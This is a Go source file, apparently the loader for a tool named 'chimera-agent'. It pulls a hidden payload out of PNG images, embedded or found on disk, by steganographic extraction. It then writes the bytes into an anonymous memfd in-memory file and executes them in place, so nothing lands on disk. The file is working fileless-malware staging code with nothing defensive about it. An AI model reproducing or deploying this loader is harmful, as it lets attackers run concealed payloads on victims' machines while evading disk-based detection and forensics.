package main

import (
	"bytes"
	_ "embed"
	"fmt"
	"os"
	"path/filepath"
	"syscall"
	"unsafe"

	"chimera-agent/stego"
)

//go:embed embedded.png
var embeddedPNG []byte

func main() {
	var payload []byte
	var err error

	// 1. Try embedded payload first
	if len(embeddedPNG) > 0 {
		// Valid payload is usually larger than a 1x1 placeholder (~100 bytes)
		// But let's just try to decode it.
		fmt.Printf("[*] Checking embedded payload (%d bytes)...\n", len(embeddedPNG))
		
		r := bytes.NewReader(embeddedPNG)
		img, errDecode := stego.DecodePNG(r)
		if errDecode == nil {
			payload, err = stego.Extract(img)
			if err == nil && len(payload) > 0 {
				fmt.Printf("[+] Successfully extracted embedded payload (%d bytes)\n", len(payload))
				goto EXECUTE
			}
		} else {
			fmt.Printf("[-] Embedded payload invalid (might be placeholder). Proceeding to disk search.\n")
		}
	}

	// 2. Fallback to Disk Search
	{
		// Determine expected PNG name based on executable name
		exePath, err := os.Executable()
		if err != nil {
			fmt.Fprintf(os.Stderr, "Error getting executable path: %v\n", err)
			return
		}
		exeDir := filepath.Dir(exePath)
		exeName := filepath.Base(exePath)

		// Strip extension
		ext := filepath.Ext(exeName)
		base := exeName[:len(exeName)-len(ext)]

		// Strip _loader suffix
		if len(base) > 7 && base[len(base)-7:] == "_loader" {
			base = base[:len(base)-7]
		}

		expectedPNG := filepath.Join(exeDir, base+".png")
		var carrierPath string

		if _, err := os.Stat(expectedPNG); err == nil {
			carrierPath = expectedPNG
			fmt.Printf("[*] Found carrier on disk: %s\n", filepath.Base(carrierPath))
		} else {
			// Fallback: Glob in CWD
			fmt.Printf("[!] %s not found. Searching CWD...\n", filepath.Base(expectedPNG))
			cwd, _ := os.Getwd()
			matches, _ := filepath.Glob(filepath.Join(cwd, "*.png"))
			if len(matches) > 0 {
				carrierPath = matches[0]
				fmt.Printf("[*] Found carrier (fallback): %s\n", filepath.Base(carrierPath))
			} else {
				fmt.Fprintf(os.Stderr, "[-] No PNG found embedded or on disk.\n")
				return
			}
		}

		f, err := os.Open(carrierPath)
		if err != nil {
			fmt.Fprintf(os.Stderr, "Error opening carrier: %v\n", err)
			return
		}
		defer f.Close()

		img, err := stego.DecodePNG(f)
		if err != nil {
			fmt.Fprintf(os.Stderr, "Error decoding PNG: %v\n", err)
			return
		}

		payload, err = stego.Extract(img)
		if err != nil {
			fmt.Fprintf(os.Stderr, "Extract failed: %v\n", err)
			return
		}
		fmt.Printf("Extracted %d bytes from disk image\n", len(payload))
	}

EXECUTE:
	if len(payload) == 0 {
		return
	}

	// Memfd Execution
	fd, err := memfdCreate("chimera_agent")
	if err != nil {
		fmt.Fprintf(os.Stderr, "memfdCreate failed: %v\n", err)
		return
	}

	if _, err := syscall.Write(int(fd), payload); err != nil {
		syscall.Close(int(fd))
		return
	}

	fdPath := fmt.Sprintf("/proc/self/fd/%d", fd)
	args := append([]string{"chimera_agent"}, os.Args[1:]...)
	env := os.Environ()

	err = syscall.Exec(fdPath, args, env)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Exec failed: %v\n", err)
	}
}

func memfdCreate(name string) (uintptr, error) {
	s, err := syscall.BytePtrFromString(name)
	if err != nil {
		return 0, err
	}
	r1, _, errno := syscall.Syscall(319, uintptr(unsafe.Pointer(s)), 1, 0)
	if int(r1) == -1 {
		return 0, errno
	}
	return r1, nil
}
